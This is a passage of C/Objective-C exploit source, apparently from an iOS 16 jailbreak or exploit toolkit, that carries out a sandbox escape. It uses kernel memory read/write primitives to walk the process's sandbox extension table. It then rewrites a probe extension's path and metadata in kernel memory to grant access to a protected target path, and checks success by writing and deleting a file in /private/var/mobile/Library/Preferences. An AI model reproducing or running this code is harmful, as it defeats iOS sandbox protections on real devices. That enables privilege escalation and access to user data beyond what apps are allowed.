        uint64_t node = S(ds_kread64(table + (uint64_t)bucket * 8));
        for (int depth = 0; depth < 8 && K_ios16(node); depth++) {
            uint64_t next_node = S(ds_kread64(node + 0x00));
            uint64_t ext = S(ds_kread64(node + 0x08));
            uint64_t class_ptr = S(ds_kread64(node + 0x10));
            if (ios16_class_name_known(class_ptr) && K_ios16(ext)) {
                uint64_t path = S(ds_kread64(ext + OFF_EXT_DATA));
                uint64_t len = ds_kread64(ext + OFF_EXT_DATALEN);
                if (K_ios16(path) && len > 0 && len < PATH_MAX) {
                    return true;
                }
            }
            if (!next_node || next_node == node) break;
            node = next_node;
        }
    }

    return false;
}

static uint64_t ios16_extension_table(uint64_t sandbox) {
    uint64_t table = S(ds_kread64(sandbox + IOS16_OFF_SANDBOX_EXT_TABLE));
    if (ios16_ext_table_looks_valid(table)) {
        return table;
    }

    table = S(ds_kread64(sandbox + OFF_SANDBOX_EXT_SET));
    if (ios16_ext_table_looks_valid(table)) {
        return table;
    }

    return 0;
}

static char *ios16_issue_token(const char *extension_class, const char *path) {
    if (!extension_class || !path) return NULL;

    void *h = dlopen("libsandbox.dylib", RTLD_NOW);
    if (!h) h = dlopen("/usr/lib/libsandbox.dylib", RTLD_NOW);
    if (!h) return NULL;

    typedef char *(*issue_to_self_t)(const char *, const char *, int);
    typedef char *(*issue_file_t)(const char *, const char *, int);
    typedef void (*free_token_t)(char *);

    issue_to_self_t issue_to_self = (issue_to_self_t)dlsym(h, "sandbox_extension_issue_file_to_self");
    issue_file_t issue_file = (issue_file_t)dlsym(h, "sandbox_extension_issue_file");

    char *token = NULL;
    if (issue_to_self) {
        token = issue_to_self(extension_class, path, 0);
    }
    if (!token && issue_file) {
        token = issue_file(extension_class, path, 0);
    }
    if (!token) return NULL;

    char *copy = strdup(token);
    free_token_t free_token = (free_token_t)dlsym(h, "sandbox_extension_free");
    if (free_token) {
        free_token(token);
    } else {
        free(token);
    }
    return copy;
}

static int64_t ios16_seed_path(NSString *path) {
    if (path.length == 0) return -1;

    const char *classes[] = {
        "com.apple.app-sandbox.read-write",
        "com.apple.app-sandbox.read",
        "com.apple.app-sandbox.write",
    };

    const char *cpath = path.fileSystemRepresentation;
    for (size_t i = 0; i < sizeof(classes) / sizeof(classes[0]); i++) {
        char *token = ios16_issue_token(classes[i], cpath);
        if (!token) continue;

        int64_t handle = sandbox_extension_consume(token);
        free(token);
        return handle;
    }

    return -1;
}

static int64_t ios16_seed_probe(void) {
    @autoreleasepool {
        NSArray<NSString *> *dirs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
        NSString *docs = dirs.firstObject ?: NSHomeDirectory();
        NSString *probe = [docs stringByAppendingPathComponent:@"lara-sbx-probe"];
        if (probe.length == 0) return -1;

        [[NSFileManager defaultManager] createDirectoryAtPath:probe
                                  withIntermediateDirectories:YES
                                                   attributes:nil
                                                        error:nil];
        return ios16_seed_path(probe);
    }
}

static bool ios16_find_extension(uint64_t sandbox, const char *class_name, int64_t handle, bool any_handle, uint64_t *out_ext) {
    if (out_ext) *out_ext = 0;
    uint64_t table = ios16_extension_table(sandbox);
    if (!K_ios16(table)) return false;

    for (int bucket = 0; bucket < IOS16_BUCKET_COUNT; bucket++) {
        uint64_t node = S(ds_kread64(table + (uint64_t)bucket * 8));
        for (int node_depth = 0; node_depth < 8 && K_ios16(node); node_depth++) {
            uint64_t next_node = S(ds_kread64(node + 0x00));
            uint64_t ext = S(ds_kread64(node + 0x08));
            uint64_t class_ptr = S(ds_kread64(node + 0x10));
            if (ios16_class_name_is(class_ptr, class_name)) {
                for (int ext_depth = 0; ext_depth < 8 && K_ios16(ext); ext_depth++) {
                    uint64_t next_ext = S(ds_kread64(ext + 0x00));
                    uint64_t ext_handle = ds_kread64(ext + 0x08);
                    if (any_handle || (int64_t)ext_handle == handle) {
                        if (out_ext) *out_ext = ext;
                        return true;
                    }
                    if (!next_ext || next_ext == ext) break;
                    ext = next_ext;
                }
            }
            if (!next_node || next_node == node) break;
            node = next_node;
        }
    }

    return false;
}

static bool ios16_path_has_prefix(uint64_t addr, const char *prefix) {
    if (!K_ios16(addr) || !prefix) return false;

    size_t len = strlen(prefix);
    char got[PATH_MAX] = {0};
    if (len >= sizeof(got)) return false;

    for (size_t off = 0; off < len; off += 8) {
        uint64_t q = ds_kread64(addr + off);
        size_t n = len - off;
        if (n > 8) n = 8;
        memcpy(got + off, &q, n);
    }

    return memcmp(got, prefix, len) == 0;
}

static bool ios16_set_extension_path(uint64_t ext, const char *target) {
    uint64_t path = S(ds_kread64(ext + OFF_EXT_DATA));
    if (!K_ios16(path) || !target) return false;

    uint64_t target_len = (uint64_t)strlen(target);
    uint64_t first = path & ~(uint64_t)(KRW_LEN - 1);
    uint64_t end = path + target_len + 1;
    if (!K_ios16(first)) return false;

    for (uint64_t base = first; base < end; base += KRW_LEN) {
        uint8_t block[KRW_LEN];
        ds_kread(base, block, KRW_LEN);
        for (uint64_t addr = base; addr < base + KRW_LEN; addr++) {
            if (addr < path || addr >= end) continue;
            uint64_t idx = addr - path;
            block[addr - base] = (idx < target_len) ? (uint8_t)target[idx] : 0;
        }
        ds_kwritezoneelement(base, block, KRW_LEN);
    }

    bool wrote_len = ios16_write64_in_block(ext + OFF_EXT_DATALEN, target_len);
    return wrote_len && ds_kread64(ext + OFF_EXT_DATALEN) == target_len && ios16_path_has_prefix(path, target);
}

static bool ios16_test_root_access(void) {
    DIR *dir = opendir(IOS16_TARGET_PATH);
    if (dir) closedir(dir);

    int fd = open("/private/var/mobile/Library/Preferences/lara-sbx-access.txt", O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return false;

    const char marker[] = "lara-sbx-test\n";
    ssize_t written = write(fd, marker, sizeof(marker) - 1);
    close(fd);
    int unlinked = unlink("/private/var/mobile/Library/Preferences/lara-sbx-access.txt");
    return dir != NULL && written == (ssize_t)(sizeof(marker) - 1) && unlinked == 0;
}

static int ios16_sbx_escape(uint64_t self_proc) {
    if (!self_proc) {
        self_proc = ourproc();
    }
    if (!self_proc) {
        sbx_log("iOS16 sandbox escape failed: no self proc");
        return -1;
    }

    uint64_t ucred = sbx_ucredbyproc(self_proc);
    if (!ucred) return -1;

    uint64_t label = S(ds_kread64(ucred + OFF_UCRED_CR_LABEL));
    if (!K_ios16(label)) return -1;

    uint64_t sandbox = S(ds_kread64(label + OFF_LABEL_SANDBOX));
    if (!K_ios16(sandbox)) return -1;

    int64_t probe_handle = ios16_seed_probe();
    if (probe_handle < 0) {
        sbx_log("iOS16 sandbox escape failed: no probe extension");
        return -1;
    }

    uint64_t probe_ext = 0;
    uint64_t container_ext = 0;
    if (!ios16_find_extension(sandbox, "com.apple.app-sandbox.read-write", probe_handle, false, &probe_ext) || !K_ios16(probe_ext)) {
        sbx_log("iOS16 sandbox escape failed: probe extension not found");
        return -1;
    }
    if (!ios16_find_extension(sandbox, "com.apple.sandbox.container", 0, true, &container_ext) || !K_ios16(container_ext)) {
        sbx_log("iOS16 sandbox escape failed: container extension not found");
        return -1;
    }

    if (!ios16_write64_in_block(probe_ext + OFF_EXT_DATALEN, 1)) {
        return -1;
    }

    uint64_t container_meta = ds_kread64(container_ext + IOS16_OFF_EXT_META);
    if (!ios16_write64_in_block(probe_ext + IOS16_OFF_EXT_META, container_meta)) {
        return -1;
    }

    if (!ios16_set_extension_path(probe_ext, IOS16_TARGET_PATH)) {
        return -1;
    }

    if (!ios16_test_root_access()) {
        sbx_log("iOS16 sandbox escape verification failed");
        return -1;
    }

    sbx_log("iOS16 sandbox escape succeeded");
    return 0;
}
